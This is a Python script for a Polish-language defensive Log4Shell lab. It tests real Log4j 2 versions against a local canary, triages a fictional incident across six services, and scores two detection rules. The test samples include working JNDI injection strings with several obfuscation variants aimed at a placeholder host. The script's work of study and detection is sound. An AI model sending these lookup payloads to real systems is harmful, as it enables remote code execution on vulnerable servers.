"""Lab 39/01: Log4Shell oczami obrońcy.

Część 1: prawdziwe wersje Log4j 2 i bezpieczny „kanarek” na 127.0.0.1, który tylko liczy połączenia (nie wysyła kodu).
Część 2: zmyślony incydent w sześciu usługach: spis, logi HTTP, ruch wychodzący i procesy.
Część 3: dwie reguły wykrywania na 14 wpisach.
Uruchomienie:  python -I ns39_01_log4shell_lab.py [--json]      Potrzebne: Java 17+ (JAVA_HOME).
Pliki JAR bierze z LAB_LOG4J albo pobiera z Maven Central do katalogu tymczasowego i sprawdza SHA-256. Nie wstawiaj ich do projektu.
"""
import hashlib, json, os, re, subprocess, sys, tempfile, urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.stdout.reconfigure(encoding='utf-8')
TU = Path(__file__).resolve().parent / 'ns39_01_log4j_lab'
SHA = {
    'log4j-api-2.14.1.jar': '8caf58db006c609949a0068110395a33067a2bad707c3da35e959c0473f9a916',
    'log4j-api-2.15.0.jar': 'c8c33e7e8e05496dae69cf0caac8c3092cffd937a164526e92922d2d566d0a55',
    'log4j-api-2.16.0.jar': 'cbbcef7b57fef115a788395e6e11cdf92c01c1d606652c493d40d3c81766b9fc',
    'log4j-api-2.17.1.jar': 'b0d8a4c8ab4fb8b1888d0095822703b0e6d4793c419550203da9e69196161de4',
    'log4j-core-2.14.1.jar': 'ade7402a70667a727635d5c4c29495f4ff96f061f12539763f6f123973b465b0',
    'log4j-core-2.15.0.jar': '419a8512895971b7b4f4f33e620d361254e5c9552b904b0474b09ddd4a6a220b',
    'log4j-core-2.16.0.jar': '5d241620b10e3f1475320bc9552cf7bcfa27eeb9b1b6a891449e76db4b4a02a8',
    'log4j-core-2.17.1.jar': 'c967f223487980b9364e94a7c7f9a8a01fd3ee7c19bdbf0b0f9f8cb8511f3d41',
}
WERSJE = [('2.14.1', False), ('2.14.1', True), ('2.15.0', False), ('2.16.0', False), ('2.17.1', False)]


def jar(kat, a, w):
    f = kat / f'log4j-{a}-{w}.jar'
    if not f.exists():
        urllib.request.urlretrieve(f'https://repo1.maven.org/maven2/org/apache/logging/log4j/log4j-{a}/{w}/{f.name}', f)
    if hashlib.sha256(f.read_bytes()).hexdigest() != SHA[f.name]:
        raise SystemExit('Zły skrót pliku ' + f.name)
    return str(f)


def proba(kat, w, flaga):
    cp = os.pathsep.join([jar(kat, 'api', w), jar(kat, 'core', w), str(TU)])
    java = str(Path(os.environ['JAVA_HOME']) / 'bin' / 'java')
    r = subprocess.run([java] + (['-Dlog4j2.formatMsgNoLookups=true'] if flaga else []) + ['-cp', cp, str(TU / 'Proba.java')], capture_output=True, text=True, timeout=60)
    return {'wersja': w, 'flaga': flaga, **json.loads(r.stdout.strip().splitlines()[-1])}


# usługa: wersja log4j-core (None = brak), skąd wiemy
SPIS = {'sklep': ('2.14.1', 'SBOM'), 'kursy': ('2.14.1', 'SBOM'), 'faktury': ('2.17.1', 'SBOM'), 'panel': (None, 'SBOM: tylko log4j-api'),
        'raporty': ('2.14.1', 'SBOM'), 'szukaj': ('2.11.2', 'skan plików, ukryty w dużym JAR')}
HTTP = [('10:02', 'sklep'), ('10:02', 'kursy'), ('10:03', 'faktury'), ('10:03', 'panel'), ('10:04', 'szukaj')]      # napis ${jndi: w nagłówku lub polu
RUCH = [('10:02', 'sklep', 'LDAP 1389', 'przepuszczone'), ('10:02', 'sklep', 'HTTP 8000', 'przepuszczone'), ('10:02', 'kursy', 'LDAP 1389', 'zablokowane'),
        ('10:04', 'szukaj', 'LDAP 1389', 'przepuszczone'), ('10:41', 'raporty', 'DNS', 'przepuszczone')]
PROCESY = [('10:02', 'sklep', 'java -> sh -> curl'), ('03:00', 'faktury', 'java -> pdfgen')]


def ocen(u):
    w = SPIS[u][0]
    podatna = w is not None and tuple(map(int, w.split('.'))) < (2, 15, 0)
    proba_ = any(x[1] == u for x in HTTP)
    wych = [x for x in RUCH if x[1] == u]
    obcy = [x for x in PROCESY if x[1] == u and ' sh' in x[2]]
    if not podatna:
        stan = 'próba bez skutku'
    elif obcy:
        stan = 'wykonano obcy proces'
    elif any(x[3] == 'przepuszczone' for x in wych):
        stan = 'połączenie wyszło, skutek nieznany'
    elif wych:
        stan = 'podatna, wyjście zablokowane'
    else:
        stan = 'podatna, brak śladów'
    return [u, w or 'brak', podatna, proba_, [f'{x[2]} {x[3]}' for x in wych], stan]


WPISY = [('${jndi:ldap://a.example/x}', 1), ('${JNDI:LDAP://a.example/x}', 1), ('${${lower:j}ndi:ldap://a.example/x}', 1), ('${${::-j}${::-n}${::-d}${::-i}:rmi://a.example/x}', 1), ('%24%7Bjndi%3Aldap%3A%2F%2Fa.example%2Fx%7D', 1),
         ('${jndi:dns://a.example/x}', 1), ('${${env:BRAK:-j}ndi:ldap://a.example/x}', 1), ('${java:version}', 0), ('Kurs: JNDI i LDAP w Javie', 0), ('cena ${kwota} zł', 0), ('wyszukaj jndi:ldap przykład', 0),
         ('Mozilla/5.0', 0), ('${user.name}', 0), ('j n d i', 0)]


def uprosc(t):
    for _ in range(5):
        n = urllib.request.unquote(t)
        n = re.sub(r'\$\{(?:lower|upper):([^${}]*)\}', r'\1', n, flags=re.I)
        n = re.sub(r'\$\{[^${}]*:-([^${}]*)\}', r'\1', n)
        if n == t:
            break
        t = n
    return t.lower()


def main():
    wlasny = os.environ.get('LAB_LOG4J')
    with tempfile.TemporaryDirectory() as t:
        kat = Path(wlasny or t)
        for w in {x[0] for x in WERSJE}:
            for a in ('api', 'core'):
                jar(kat, a, w)
        with ThreadPoolExecutor(5) as p:
            W = {'wersje': list(p.map(lambda x: proba(kat, *x), WERSJE))}
    W['uslugi'] = [ocen(u) for u in SPIS]
    reg = {'dokładny napis': lambda x: '${jndi:' in x, 'po uproszczeniu': lambda x: '${jndi:' in uprosc(x)}
    W['reguly'] = {n: [sum(f(x) for x, z in WPISY if z), sum(z for _, z in WPISY), sum(f(x) for x, z in WPISY if not z)] for n, f in reg.items()}
    print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))


if __name__ == '__main__':
    main()
